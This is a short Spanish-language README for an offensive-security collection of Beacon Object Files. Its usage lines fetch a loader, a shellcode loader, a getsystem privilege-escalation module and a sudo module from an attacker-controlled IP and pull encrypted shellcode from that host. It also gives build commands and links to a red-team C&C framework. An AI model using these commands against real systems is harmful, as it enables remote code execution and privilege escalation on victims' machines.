# probofs
bofs pro

## BOF PRO
- Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80/cipher.bin/key.bin
- Ejemplo de uso: bof:http://10.10.14.91/getsystem.x64.o
- Ejemplo de uso: bof:http://10.10.14.91/shellcodeloader.x64.o 6220/ntdll.dll/NtClose/10.10.14.91:80/shellcode.bin
- Ejemplo de uso: bof:http://10.10.14.91/sudo.x64.o

## BUILDS

- se compila asi: ./buid.sh loader.c loader.x64.o
- se compila asi: ./buid.sh getsystem.c getsystem.x64.o
- se compila asi: ./buid.sh shellcodeloader.c shellcodeloader.x64.o
- se compila asi: ./buid.sh sudo.c sudo.x64.o


---
### Grisuno Offensive Security Ecosystem
This tool is part of a broader, synergistic RedTeam workflow:
- [LazyOwn](https://github.com/grisuno/LazyOwn): RedTeam/APT framework with AI-powered C&C, rootkits and malleable implants (Windows/Linux/Mac).
- [LazyOwnBT](https://github.com/grisuno/LazyOwnBT): Advanced complementary toolkit for BlueTeam professionals.
- [Lazymapd](https://github.com/grisuno/Lazymapd): Fast, customizable port scanner for firewall evasion.
